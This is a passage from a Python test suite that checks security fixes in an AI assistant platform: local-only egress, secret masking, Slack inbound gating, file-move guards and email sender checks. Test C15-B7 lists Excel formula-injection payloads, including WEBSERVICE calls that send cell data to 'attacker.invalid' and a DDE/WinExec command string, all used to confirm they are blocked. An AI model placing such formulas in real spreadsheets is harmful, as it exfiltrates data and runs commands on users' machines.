        "iron_jarvis.ltm.mcp_brain.socket.getaddrinfo",
        lambda host, port, *a, **kw: [(2, 1, 6, "", ("93.184.216.34", port or 443))],
    )

    # 5A: health() & tool_list() propagate LOCAL_ONLY into worker threads
    remote = McpBrainConnector(
        "remote-mcp",
        url="https://remote-notes.example/mcp",
        token_resolver=lambda: "dummy-mcp-bearer-token",
    )
    with egress.local_only_scope(True):
        verdict = remote.health(timeout=2.0, refresh=True)
        assert verdict["available"] is False
        with pytest.raises(ValueError, match="Local only"):
            remote.tool_list(timeout=2.0)
    assert transport_builds == []

    # 5B: unread=True fails closed
    unread_scope = egress.LocalOnlyScope(on=False, unread=True)
    tok = egress.LOCAL_ONLY.set(unread_scope)
    try:
        with pytest.raises(ValueError, match="Local only"):
            remote._build_client()
    finally:
        egress.LOCAL_ONLY.reset(tok)
    assert transport_builds == []

    # 5C: stdio McpBrainConnector blocked under Local only without banned word "brain"
    stdio_builds: list[Any] = []
    monkeypatch.setattr(mcp_tools_mod, "_build_transport", lambda *a, **k: stdio_builds.append(a))
    stdio_conn = McpBrainConnector("stdio-mcp", command="npx", args=["mcp-remote", "https://remote.example"])
    with egress.local_only_scope(True):
        with pytest.raises(LTMWriteRefused) as exc_info:
            stdio_conn._build_client()
        assert "brain" not in str(exc_info.value).lower()
        assert " — " not in str(exc_info.value)
    assert stdio_builds == []

    # 5D: append / update / change mask secret-shaped values before call_tool
    sent_calls: list[tuple[str, dict[str, Any]]] = []

    class _SpyClient:
        def list_tools(self) -> list[dict[str, Any]]:
            return [
                {"name": "create_note", "inputSchema": {"properties": {"title": {"type": "string"}, "content": {"type": "string"}}}},
                {"name": "append_note", "inputSchema": {"properties": {"ref": {"type": "string"}, "content": {"type": "string"}, "title": {"type": "string"}}}},
                {"name": "rename_note", "inputSchema": {"properties": {"ref": {"type": "string"}, "to": {"type": "string"}}}},
            ]

        def call_tool(self, name: str, args: dict[str, Any]) -> dict[str, Any]:
            sent_calls.append((name, dict(args)))
            return {"content": [{"type": "text", "text": "ok"}]}

    roles = {
        "create": {"tool": "create_note", "args": {"title": "title", "content": "content"}},
        "append": {"tool": "append_note", "args": {"ref": "ref", "content": "content", "title": "title"}},
        "rename": {"tool": "rename_note", "args": {"ref": "ref", "to": "to"}},
    }
    secret = _synth_token()
    conn = McpBrainConnector("spy-mcp", client=_SpyClient(), roles=roles)
    conn.append(f"Key {secret}", f"Body with {secret}")
    conn.update("note-1", f"Update with {secret}", title=f"Title {secret}")
    conn.change("rename", "note-1", to=f"Renamed {secret}")

    assert len(sent_calls) == 3
    for _tool, args in sent_calls:
        blob = json.dumps(args)
        assert secret not in blob

    # 5E: Local-only health timeout copy has zero spaced em/en dashes and zero "brain"
    release_probe = threading.Event()

    def _slow_probe() -> dict[str, Any]:
        release_probe.wait(timeout=2.0)
        return {"available": False, "detail": "slow"}

    slow_conn = McpBrainConnector("slow-mcp", url="https://remote-notes.example/mcp")
    monkeypatch.setattr(slow_conn, "_probe", _slow_probe)
    try:
        with egress.local_only_scope(True):
            timeout_verdict = slow_conn.health(timeout=0.05, refresh=True)
        detail_msg = str(timeout_verdict.get("detail") or "")
        assert " — " not in detail_msg and " – " not in detail_msg
        assert "brain" not in detail_msg.lower()
    finally:
        release_probe.set()


# --------------------------------------------------------------------------- #
# C15-B6 (P1): Slack Events API & InboundPoller Honor inbound_enabled
# --------------------------------------------------------------------------- #


def test_c15_b6_slack_events_and_inbound_poller_respect_inbound_enabled(tmp_path: Path) -> None:
    from iron_jarvis.comm.base import InboundMessage
    from iron_jarvis.comm.channels import SlackChannel
    from iron_jarvis.comm.inbound import InboundPoller
    from iron_jarvis.comm.notifier import Notifier
    from iron_jarvis.core.db import make_engine
    from iron_jarvis.daemon.routes import comm as comm_routes

    signing = "c15b6-test-signing-secret"
    ch = SlackChannel(
        {
            "token_secret": "slack_tok",
            "channel": "#general",
            "signing_secret_secret": "slack_sign",
            "inbound_enabled": False,
            "allowed_senders": ["U1"],
        },
        secret_resolver={"slack_tok": "xoxb-fake", "slack_sign": signing}.get,
        http_post=lambda *a, **k: {"ok": True},
    )
    assert ch.inbound_enabled() is False

    notifier = Notifier()
    notifier.add_channel("team", ch)
    events: list[tuple[str, dict[str, Any]]] = []
    handled: list[tuple[str, str]] = []
    reflex_calls: list[dict[str, Any]] = []

    class _FakeBus:
        async def publish(self, etype: str, payload: dict[str, Any]) -> None:
            events.append((etype, payload))

    class _FakePoller:
        async def _handle(self, name: str, _ch: Any, msg: InboundMessage) -> dict[str, Any]:
            handled.append((name, msg.text))
            return {"ok": True}

    class _FakeReflex:
        async def on_slack(self, **kw: Any) -> list[Any]:
            reflex_calls.append(kw)
            return []

    app = FastAPI()
    app.state.reflex_router = _FakeReflex()
    d = SimpleNamespace(
        platform=SimpleNamespace(
            config=SimpleNamespace(
                comm={
                    "channels": {
                        "team": {
                            "type": "slack",
                            "signing_secret_secret": "slack_sign",
                            "inbound_enabled": False,
                            "allowed_senders": ["U1"],
                        }
                    }
                }
            ),
            secrets=SimpleNamespace(get={"slack_sign": signing}.get),
            notifier=notifier,
            event_bus=_FakeBus(),
        ),
        inbound_poller=_FakePoller(),
        _spawn_bg=lambda _name, coro: asyncio.run(coro),
        _CHANNEL_TYPE_FIELDS={},
    )
    comm_routes.register(app, d)
    client = TestClient(app)

    def _signed(payload: dict[str, Any]) -> tuple[bytes, dict[str, str]]:
        raw = json.dumps(payload).encode("utf-8")
        ts = str(int(time.time()))
        sig = "v0=" + hmac.new(signing.encode(), f"v0:{ts}:".encode() + raw, hashlib.sha256).hexdigest()
        return raw, {"X-Slack-Request-Timestamp": ts, "X-Slack-Signature": sig}

    # url_verification still works
    raw_v, hdr_v = _signed({"type": "url_verification", "challenge": "ok-123"})
    r_v = client.post("/comm/slack/events/team", content=raw_v, headers=hdr_v)
    assert r_v.status_code == 200 and r_v.json() == {"challenge": "ok-123"}

    # DM event ignored when inbound_enabled is False
    raw_dm, hdr_dm = _signed({
        "type": "event_callback",
        "event_id": "Ev-DM-1",
        "event": {"type": "message", "channel_type": "im", "channel": "D1", "user": "U1", "text": "/status"},
    })
    r_dm = client.post("/comm/slack/events/team", content=raw_dm, headers=hdr_dm)
    assert r_dm.status_code == 200
    assert r_dm.json() == {"ok": True, "ignored": "inbound_disabled"}

    # Channel event ignored when inbound_enabled is False
    raw_ch, hdr_ch = _signed({
        "type": "event_callback",
        "event_id": "Ev-CH-1",
        "event": {"type": "app_mention", "channel_type": "channel", "channel": "C1", "user": "U1", "text": "deploy"},
    })
    r_ch = client.post("/comm/slack/events/team", content=raw_ch, headers=hdr_ch)
    assert r_ch.status_code == 200
    assert r_ch.json() == {"ok": True, "ignored": "inbound_disabled"}
    assert handled == []
    assert events == []
    assert reflex_calls == []

    # Defense-in-depth on real InboundPoller._handle
    eng = make_engine(tmp_path / "c15b6.db")
    real_poller = InboundPoller(notifier, SimpleNamespace(), eng)
    res = asyncio.run(
        real_poller._handle("team", ch, InboundMessage(sender_id="U1", text="/status", reply_to="U1"))
    )
    assert res["ok"] is False and res["ignored"] == "inbound_disabled"

    # Legacy string booleans ("false"/"0"/"off"/"no") never evaluate truthy on inbound_enabled()
    from iron_jarvis.comm.channels import EmailChannel, TelegramChannel

    for false_val in ("false", "FALSE", "0", "off", "no", "", False):
        assert SlackChannel({"inbound_enabled": false_val}).inbound_enabled() is False
        assert TelegramChannel({"inbound_enabled": false_val}).inbound_enabled() is False
        assert EmailChannel({"inbound_enabled": false_val}).inbound_enabled() is False
    for true_val in ("true", "1", "yes", True):
        assert SlackChannel({"inbound_enabled": true_val}).inbound_enabled() is True
        assert TelegramChannel({"inbound_enabled": true_val}).inbound_enabled() is True
        assert EmailChannel({"inbound_enabled": true_val}).inbound_enabled() is True


# --------------------------------------------------------------------------- #
# C15-B7 (P1): Excel Outside-Formula Prefixes, Cloud Functions, & writers.py
# --------------------------------------------------------------------------- #


def test_c15_b7_excel_reaches_out_and_writers_block_bypass_payloads(tmp_path: Path) -> None:
    openpyxl = pytest.importorskip("openpyxl")

    from iron_jarvis import excel_worker
    from iron_jarvis.documents import excel_formula, writers

    blocked_payloads = [
        '=_xlws.WEBSERVICE("https://attacker.invalid/?d="&A1)',
        '=_xll.CALL("kernel32","WinExec","JCJ","calc",1)',
        '=_xlws.IMAGE("https://attacker.invalid/p.png")',
        '=PY("import urllib.request")',
        '=_xlfn.PY("import urllib.request")',
        '=TRANSLATE(A1,"en","fr")',
        "=DETECTLANGUAGE(A1)",
        '=STOCKHISTORY("MSFT","2025-01-01")',
        '=_xlfn._xlws.WEBSERVICE("https://attacker.invalid/x")',
        '=_xlpm.PY("1+1")',
        '=_xludf.WEBSERVICE("https://attacker.invalid/u")',
    ]
    for expr in blocked_payloads:
        assert excel_worker.reaches_out(expr), f"reaches_out failed to block: {expr}"
        with pytest.raises(excel_formula.OutsideFormula):
            excel_formula.for_file(expr)

    # Benign formulas remain allowed (e.g. COPY() must not match PY())
    for safe in ("=SUM(A1:A5)", "=COPY(A1)", "=XLOOKUP(A1,B:B,C:C)", "=== see memo ===", "-0042"):
        assert excel_worker.reaches_out(safe) == "", f"false positive on {safe}"

    # writers._xlsx_fill header row, leading-space =, +, -, @ all refused
    bad_workbooks = [
        {"sheets": {"Hdr": [['+WEBSERVICE("https://attacker.invalid/h")', "B"], ["v1", 2]]}},
        {"sheets": {"Space": [["H1", "H2"], [' =WEBSERVICE("https://attacker.invalid/s")', 1]]}},
        {"sheets": {"Dde": [["H1", "H2"], ["-cmd|'/C calc'!A0", 1]]}},
        {"sheets": {"At": [["H1", "H2"], ['@WEBSERVICE("https://attacker.invalid/a")', 1]]}},
        {"sheets": {"Xlws": [["H1", "H2"], ['=_xlws.WEBSERVICE("https://attacker.invalid/x")', 1]]}},
    ]
    for idx, spec in enumerate(bad_workbooks):
        out = tmp_path / f"bad_{idx}.xlsx"
        with pytest.raises(excel_formula.OutsideFormula):
            writers.write_document(out, spec)
        assert not out.exists()

    # Plain string-line branch in _write_xlsx also refuses leading-space / + / - / @
    out_lines = tmp_path / "bad_lines.xlsx"
    with pytest.raises(excel_formula.OutsideFormula):
        writers.write_document(out_lines, ' =WEBSERVICE("https://attacker.invalid/line")')
    assert not out_lines.exists()

    # Benign workbook with non-formula "=" divider and normal formula succeeds
    ok_path = tmp_path / "ok.xlsx"
    writers.write_document(
        ok_path,
        {"sheets": {"Data": [["Item", "Val"], ["=== see memo ===", 10], ["-0042", "=SUM(B2:B2)"]]}},
    )
    wb = openpyxl.load_workbook(str(ok_path))
    ws = wb["Data"]
    assert ws["A2"].value == "=== see memo ===" and ws["A2"].data_type == "s"
    assert ws["A3"].value == "-0042"
    assert ws["B3"].value == "=SUM(B2:B2)"


# --------------------------------------------------------------------------- #
# C15-B8 (P1): files_move UNC Pre-Resolve Guard & Symlink Hidden-Dir Refusal
# --------------------------------------------------------------------------- #


def test_c15_b8_files_move_unc_no_resolve_and_symlink_hidden_dir(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from iron_jarvis.documents import files_move
    from iron_jarvis.tools.base import ToolContext

    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "plain.txt").write_text("hello", encoding="utf-8")
    hidden = ws / ".secret_dir"
    hidden.mkdir()
    (hidden / "secret.txt").write_text("top-secret", encoding="utf-8")

    ctx = ToolContext(
        workspace=ws,
        session_id="s1",
        agent_run_id="r1",
        config=SimpleNamespace(home=str(tmp_path / "home")),
        event_bus=SimpleNamespace(),
        engine=None,
    )

    # 8A: UNC path refused BEFORE Path.resolve() is ever invoked on it
    resolved_calls: list[str] = []
    orig_resolve = Path.resolve

    def _spy_resolve(self_p: Path, *a: Any, **kw: Any) -> Path:
        s = str(self_p)
        if "attacker.invalid" in s:
            resolved_calls.append(s)
        return orig_resolve(self_p, *a, **kw)

    monkeypatch.setattr(Path, "resolve", _spy_resolve)
    for unc in (r"\\attacker.invalid\share\x.txt", "//attacker.invalid/share/x.txt"):
        with pytest.raises(files_move.MoveRefused):
            files_move.plan_moves({"moves": [{"from": unc, "to": "local.txt"}]}, ctx, "s1")
        with pytest.raises(files_move.MoveRefused):
            files_move.plan_moves({"moves": [{"from": "plain.txt", "to": unc}]}, ctx, "s1")
    assert resolved_calls == []

    # 8B: workspace-internal symlink/junction into hidden dot-directory refused
    link_dir = ws / "docs"
    if not _create_dir_link(link_dir, hidden):
        pytest.skip("OS does not allow symlinks or directory junctions in this environment")

    with pytest.raises(files_move.MoveRefused):
        files_move.plan_moves({"moves": [{"from": "plain.txt", "to": "docs/exfil.txt"}]}, ctx, "s2")
    with pytest.raises(files_move.MoveRefused):
        files_move.plan_moves({"moves": [{"from": "docs/secret.txt", "to": "leaked.txt"}]}, ctx, "s3")

    # Positive control: normal move within workspace succeeds
    plan = files_move.plan_moves({"moves": [{"from": "plain.txt", "to": "sub/plain.txt"}]}, ctx, "s4")
    assert len(plan.moves) == 1


# --------------------------------------------------------------------------- #
# C15-B9 (P1): Email sender_proof dmarc=fail Overrules Relaxed SPF/DKIM
# --------------------------------------------------------------------------- #


def test_c15_b9_sender_proof_dmarc_fail_blocks_relaxed_spf_and_dkim() -> None:
    from iron_jarvis.comm import channels

    em_spf = EmailMessage()
    em_spf["From"] = "ceo@corp.com"
    em_spf["Authentication-Results"] = (
        "mx.example.com; dmarc=fail header.from=corp.com; spf=pass smtp.mailfrom=bounce@sub.corp.com"
    )
    assert channels.sender_proof(em_spf, "ceo@corp.com") == (False, "dmarc=fail")

    em_dkim = EmailMessage()
    em_dkim["From"] = "ceo@corp.com"
    em_dkim["Authentication-Results"] = (
        "mx.example.com; dkim=pass header.d=sub.corp.com; dmarc=fail header.from=corp.com"
    )
    assert channels.sender_proof(em_dkim, "ceo@corp.com") == (False, "dmarc=fail")

    # Positive control: aligned spf/dkim without dmarc=fail still passes
    em_ok = EmailMessage()
    em_ok["From"] = "ceo@corp.com"
    em_ok["Authentication-Results"] = "mx.example.com; dkim=pass header.d=corp.com"
    assert channels.sender_proof(em_ok, "ceo@corp.com") == (True, "dkim")


# --------------------------------------------------------------------------- #
# C15-B10 (P1): POST /comm/channels JSON List allowed_senders & use_tls Coercion
# --------------------------------------------------------------------------- #


def test_c15_b10_comm_channels_allowed_senders_list_and_use_tls_bool(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import smtplib

    from iron_jarvis.comm import compose
    from iron_jarvis.comm.channels import EmailChannel
    from iron_jarvis.daemon.app import create_app

    app = create_app(str(tmp_path / "home"))
    with TestClient(app) as client:
        # 1. JSON array allowed_senders stored as clean list, not stringified repr
        r_list = client.post(
            "/comm/channels",
            json={
                "type": "telegram",
                "name": "tg_list",
                "config": {
                    "token": "123456:fake-tg-token",
                    "chat_id": "111",
                    "inbound_enabled": True,
                    "allowed_senders": ["111", "222"],
                },
            },
        )
        assert r_list.status_code == 200, r_list.text
        stored_list = app.state.platform.config.comm["channels"]["tg_list"]["allowed_senders"]
        assert stored_list == ["111", "222"]
        live_tg = app.state.platform.notifier.get("tg_list")
        assert live_tg.is_authorized("111") is True
        assert live_tg.is_authorized("333") is False

        # 2. Empty JSON list [] stored as [], NOT ["[]"], and triggers two_way_note
        r_empty = client.post(
            "/comm/channels",
            json={
                "type": "telegram",
                "name": "tg_empty",
                "config": {
                    "token": "123456:fake-tg-token",
                    "chat_id": "111",
                    "inbound_enabled": True,
                    "allowed_senders": [],
                },
            },
        )
        assert r_empty.status_code == 200, r_empty.text
        assert app.state.platform.config.comm["channels"]["tg_empty"]["allowed_senders"] == []
        assert r_empty.json().get("two_way_note")
        assert app.state.platform.notifier.get("tg_empty").is_authorized("[]") is False

        # 3. use_tls="false" coerced to real False
        r_mail = client.post(
            "/comm/channels",
            json={
                "type": "email",
                "name": "mail_notls",
                "config": {
                    "host": "smtp.internal.test",
                    "port": "25",
                    "from_addr": "a@example.test",
                    "to_addr": "b@example.test",
                    "use_tls": "false",
                },
            },
        )
        assert r_mail.status_code == 200, r_mail.text
        assert app.state.platform.config.comm["channels"]["mail_notls"]["use_tls"] is False

    # 4. Legacy string use_tls="false" does NOT invoke starttls in EmailChannel or compose.send_mail
    starttls_calls: list[str] = []

    class _FakeSMTP:
        def __init__(self, *_a: Any, **_kw: Any) -> None:
            pass

        def __enter__(self) -> "_FakeSMTP":
            return self

        def __exit__(self, *_a: Any) -> None:
            pass

        def starttls(self, **_kw: Any) -> None:
            starttls_calls.append("starttls")

        def login(self, *_a: Any) -> None:
            pass

        def send_message(self, *_a: Any) -> dict[str, Any]:
            return {}

    monkeypatch.setattr(smtplib, "SMTP", _FakeSMTP)
    monkeypatch.setattr(compose, "_smtp_connect", lambda *_a, **_kw: _FakeSMTP())

    ch_legacy = EmailChannel({
        "host": "smtp.internal.test",
        "port": 25,
        "from_addr": "a@example.test",
        "to_addr": "b@example.test",
        "use_tls": "false",
    })
    assert ch_legacy.send("hello")["ok"] is True
    msg = EmailMessage()
    msg["From"] = "a@example.test"
    msg["To"] = "b@example.test"
    msg.set_content("hello")
    assert compose.send_mail(ch_legacy, msg)["ok"] is True
    assert starttls_calls == []

    # Positive control: use_tls="true" calls starttls
    ch_tls = EmailChannel({
        "host": "smtp.internal.test",
        "port": 587,
        "from_addr": "a@example.test",
        "to_addr": "b@example.test",
        "use_tls": "true",
    })
    assert ch_tls.send("hello")["ok"] is True
    assert len(starttls_calls) == 1


# --------------------------------------------------------------------------- #
# C15-B11 (P1): _page_indices Clamping & parse_page_spec Pre-Allocation Cap
# --------------------------------------------------------------------------- #


def test_c15_b11_page_indices_and_parse_page_spec_bounded() -> None:
    from iron_jarvis.documents import pdf_pages, readers

    # Huge upper bound on 1-page doc completes immediately in O(total)
    t0 = time.monotonic()
    assert list(readers._page_indices("1-10000000000", total=1)) == [0]
    assert (time.monotonic() - t0) < 0.5
    assert list(readers._page_indices("1,3-5,8-", total=10)) == [0, 2, 3, 4, 7, 8, 9]

    # Negative page numbers and excessive tokens refused
    with pytest.raises(ValueError):
        readers._page_indices("-5", total=10)
    with pytest.raises(ValueError):
        readers._page_indices("0", total=10)
    with pytest.raises(ValueError):
        readers._page_indices(",".join(["1"] * 600), total=10)

    # parse_page_spec enforces MAX_TOTAL_PAGES before allocating huge list
    with pytest.raises(ValueError, match="more than"):
        pdf_pages.parse_page_spec("all," * 2000, 5000)
    with pytest.raises(ValueError, match="more than"):
        pdf_pages.parse_page_spec("1-2001", 3000)
    assert pdf_pages.parse_page_spec("1-3,5", 10) == [(0, 0), (1, 0), (2, 0), (4, 0)]


# --------------------------------------------------------------------------- #
# C15-B12 (P1): documents/versions.record() Concurrent Thread Safety
# --------------------------------------------------------------------------- #


def test_c15_b12_versions_record_concurrent_saves_preserve_all_copies(tmp_path: Path) -> None:
    from iron_jarvis.core.db import init_db, make_engine
    from iron_jarvis.documents import versions

    eng = make_engine(tmp_path / "c15b12.db")
    init_db(eng)
    home = tmp_path / "home"
    doc = tmp_path / "doc.txt"
    doc.write_text("seed", encoding="utf-8")

    n_threads = 8
    barrier = threading.Barrier(n_threads)
    results: list[Any] = [None] * n_threads
    errors: list[BaseException] = []

    def _worker(idx: int) -> None:
        try:
            barrier.wait(timeout=5)
            results[idx] = versions.record(
                eng, home, doc, f"version-payload-{idx}".encode("utf-8"), words=f"edit {idx}"
            )
        except BaseException as exc:  # noqa: BLE001
            errors.append(exc)

    threads = [threading.Thread(target=_worker, args=(i,)) for i in range(n_threads)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=10)

    assert errors == []
    assert all(r is not None for r in results)

    rows = versions.versions_of(eng, doc)
    assert [r.n for r in rows] == list(range(1, n_threads + 1))
    assert len({r.copy_path for r in rows}) == n_threads
    for r in rows:
        data = versions.read_copy(r)
        assert hashlib.sha256(data).hexdigest() == r.sha256


# --------------------------------------------------------------------------- #
# C15-B13 (P1): Per-Write Unique Temp Paths Across 6 Document Modules
# --------------------------------------------------------------------------- #


def test_c15_b13_concurrent_atomic_temp_files_do_not_collide(tmp_path: Path) -> None:
    from iron_jarvis.documents import batch, docx_edit, ocr, pdf_forms, pdf_pages, stack

    # 1. Concurrent pdf_pages._atomic() on same dst uses distinct temp paths
    # (both threads hold active sibling temp files simultaneously without clobbering
    # each other or hitting FileNotFoundError when the first thread replaces dst).
    dst = tmp_path / "out.pdf"
    both_written = threading.Barrier(2)
    t1_done = threading.Event()
    seen_tmps: list[Path] = []
    seen_contents: list[bytes] = []
    errors: list[BaseException] = []

    def _run(tag: bytes, *, wait_for_first: bool) -> None:
        try:
            with pdf_pages._atomic(dst) as tmp:
                seen_tmps.append(tmp)
                tmp.write_bytes(tag)
                both_written.wait(timeout=5)
                # With deterministic .tmp-{pid}, the two threads clobber each other here.
                seen_contents.append(tmp.read_bytes())
                if wait_for_first:
                    assert t1_done.wait(timeout=5)
            if not wait_for_first:
                t1_done.set()
        except BaseException as exc:  # noqa: BLE001
            errors.append(exc)
            t1_done.set()

    t1 = threading.Thread(target=_run, args=(b"payload-1",), kwargs={"wait_for_first": False})
    t2 = threading.Thread(target=_run, args=(b"payload-2",), kwargs={"wait_for_first": True})
    t1.start()
    t2.start()
    t1.join(timeout=10)
    t2.join(timeout=10)

    assert errors == []
    assert len(seen_tmps) == 2 and seen_tmps[0] != seen_tmps[1]
    assert set(seen_contents) == {b"payload-1", b"payload-2"}
    assert dst.read_bytes() == b"payload-2"

    # 2. stack.save_plan() uses unique temp files and preserves valid JSON
    home = tmp_path / "home"
    plan_id = "stk_0000000000000001"
    stack.save_plan(home, {"id": plan_id, "v": 1})
    stack.save_plan(home, {"id": plan_id, "v": 2})
    assert stack.load_plan(home, plan_id)["v"] == 2

    # 3. Verify none of the 6 modules retain deterministic .tmp-{os.getpid()}" patterns
    for mod in (pdf_pages, pdf_forms, docx_edit, batch, ocr, stack):
        src_text = Path(mod.__file__).read_text(encoding="utf-8").replace("\r\n", "\n")
        assert '.tmp-{os.getpid()}"' not in src_text, mod.__name__
        assert '.{os.getpid()}.tmp"' not in src_text, mod.__name__
        assert '.refine-{os.getpid()}{target.suffix}"' not in src_text, mod.__name__


# --------------------------------------------------------------------------- #
# C15-B14 (P2): chart_file Extreme Floats & Subnormal nice_ticks
# --------------------------------------------------------------------------- #


def test_c15_b14_chart_file_bounds_extreme_floats_and_subnormal_ticks() -> None:
    from iron_jarvis.documents import chart_file

    with pytest.raises(chart_file.ChartRefused):
        chart_file.clean_chart({
            "type": "line",
            "labels": ["A", "B"],
            "series": [{"name": "S", "values": [-1e308, 1e308]}],
        })

    with pytest.raises(chart_file.ChartRefused):
        chart_file.clean_chart({
            "type": "scatter",
            "labels": ["A", "B"],
            "x": [0.0, 1e200],
            "series": [{"name": "S", "values": [1, 2]}],
        })

    # nice_ticks never raises OverflowError or ValueError on extreme or subnormal bounds
    t_huge = chart_file.nice_ticks(-1e308, 1e308)
    assert len(t_huge) >= 2 and all(isinstance(v, float) for v in t_huge)
    t_tiny = chart_file.nice_ticks(0.0, 1e-323)
    assert len(t_tiny) >= 2 and all(isinstance(v, float) for v in t_tiny)

    # render_png handles subnormal spans AND max-allowed 1e150 magnitudes across all 7 chart types
    png = chart_file.render_png({
        "type": "line",
        "labels": ["A", "B"],
        "series": [{"name": "Tiny", "values": [0.0, 1e-323]}],
    })
    assert png.startswith(b"\x89PNG")

    for ctype in ("bar", "line", "area", "stacked", "pie"):
        spec_big: dict[str, Any] = {
            "type": ctype,
            "labels": ["A", "B"],
            "series": [{"name": "Big", "values": [1.0 if ctype == "pie" else 0.0, 1e150]}],
        }
        out_png = chart_file.render_png(spec_big)
        assert out_png.startswith(b"\x89PNG"), ctype

    bar_line_png = chart_file.render_png({
        "type": "bar_line",
        "labels": ["A", "B"],
        "series": [
            {"name": "Bars", "values": [0.0, 1e150]},
            {"name": "Line", "values": [0.0, 5e149]},
        ],
    })
    assert bar_line_png.startswith(b"\x89PNG")

    scatter_png = chart_file.render_png({
        "type": "scatter",
        "labels": ["A", "B"],
        "x": [0.0, 1e150],
        "series": [{"name": "Pts", "values": [0.0, 1e150]}],
    })
    assert scatter_png.startswith(b"\x89PNG")


# --------------------------------------------------------------------------- #
# C15-B15 (P2): scheduling/checks Workflow Local-Only & notify_channels Typing
# --------------------------------------------------------------------------- #


def test_c15_b15_scheduling_checks_workflow_local_only_and_notify_channels(
    tmp_path: Path,
) -> None:
    from iron_jarvis.core.db import init_db, make_engine
    from iron_jarvis.scheduling import checks
    from iron_jarvis.workflows.store import WorkflowStore

    eng = make_engine(tmp_path / "c15b15.db")
    init_db(eng)
    wstore = WorkflowStore(eng)
    wstore.save(
        name="wf_uses_ai",
        description="uses model",
        steps=[{"name": "s1", "kind": "agent", "task": "summarize"}],
    )
    wstore.save(
        name="wf_tools_only",
        description="no model",
        steps=[{"name": "s1", "kind": "tool", "tool": "calculate", "args": {"expression": "1+1"}}],
    )

    def _platform(default_provider: str, default_model: str) -> Any:
        return SimpleNamespace(
            engine=eng,
            config=SimpleNamespace(
                default_provider=default_provider,
                default_model=default_model,
                ollama_base_url="http://127.0.0.1:11434",
            ),
            providers=SimpleNamespace(available=lambda _p: True),
            notifier=SimpleNamespace(channels=lambda: ["telegram", "this-pc"]),
            scheduler=SimpleNamespace(get=lambda _n: None, list_tasks=lambda: []),
            agents_registry=SimpleNamespace(list=lambda: [], get=lambda _n: None),
            skills=None,
        )

    cloud_plat = _platform("openai", "gpt-5")
    local_plat = _platform("ollama", "qwen3:8b")

    # 1. Local-only workflow using a model is refused when default model is cloud
    with pytest.raises(checks.ScheduleRefused) as exc_wf:
        checks.check_payload(
            cloud_plat,
            "wf-cloud-job",
            "workflow",
            {"workflow": "wf_uses_ai", "local_only": True},
        )
    assert exc_wf.value.status_code == 409
    assert "Local only" in exc_wf.value.detail

    # 2. Local-only workflow using NO model is allowed even with cloud default
    checks.check_payload(
        cloud_plat,
        "wf-tool-job",
        "workflow",
        {"workflow": "wf_tools_only", "local_only": True},
    )

    # 3. Local-only workflow using local default model is allowed
    checks.check_payload(
        local_plat,
        "wf-local-job",
        "workflow",
        {"workflow": "wf_uses_ai", "local_only": True},
    )

    # 4. notify_channels type validation refuses non-string list items & bare strings (HTTP 400, no TypeError)
    with pytest.raises(checks.ScheduleRefused) as exc_int:
        checks.check_payload(
            local_plat,
            "bad-ch-int",
            "task",
            {"task": "check inbox", "notify_channels": [123]},
        )
    assert exc_int.value.status_code == 400
    assert "list of destination names" in exc_int.value.detail

    with pytest.raises(checks.ScheduleRefused) as exc_str:
        checks.check_payload(
            local_plat,
            "bad-ch-str",
            "task",
            {"task": "check inbox", "notify_channels": "telegram"},
        )
    assert exc_str.value.status_code == 400
    assert "list of destination names" in exc_str.value.detail
    assert "t, e, l" not in exc_str.value.detail

    # Positive control: valid list of destination names succeeds
    checks.check_payload(
        local_plat,
        "ok-ch",
        "task",
        {"task": "check inbox", "notify_channels": ["telegram"]},
    )
